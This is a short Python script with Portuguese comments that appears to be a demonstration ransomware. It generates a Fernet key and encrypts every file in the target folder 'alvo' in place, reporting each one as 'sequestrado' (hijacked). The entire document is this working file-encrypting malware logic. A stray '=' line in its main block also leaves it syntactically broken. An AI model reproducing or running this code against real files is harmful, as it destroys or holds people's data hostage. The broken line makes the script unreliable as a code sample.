import os
from cryptography.fernet import Fernet

# 1. GERAÇÃO DA CHAVE

def gerar_chave():
    chave = Fernet.generate_key()
    with open("chave.key", "wb") as key_file:
        key_file.write(chave)
    print("[+] Chave gerada com sucesso: chave.key")

# 2. FUNÇÃO DE CRIPTOGRAFIA
def encriptar_pasta(nome_pasta):
    # Carrega a chave gerada
    chave = open("chave.key", "rb").read()
    f = Fernet(chave)
    
    # Percorre os arquivos da pasta alvo
    for arquivo in os.listdir(nome_pasta):
        caminho = os.path.join(nome_pasta, arquivo)
        
        # Ignora pastas, foca apenas em arquivos
        if os.path.isfile(caminho):
            with open(caminho, "rb") as file:
                dados = file.read() # Lê os bytes originais
            
            # transforma dados em algo ilegível
            dados_criptografados = f.encrypt(dados)
            
            with open(caminho, "wb") as file:
                file.write(dados_criptografados)
            
            print(f"[*] Arquivo sequestrado: {arquivo}")


if __name__ == "__main__":
=
    gerar_chave()
    
    
    encriptar_pasta("alvo")
    print("\n[!] ALERTA: Todos os arquivos em 'alvo' foram criptografados!")
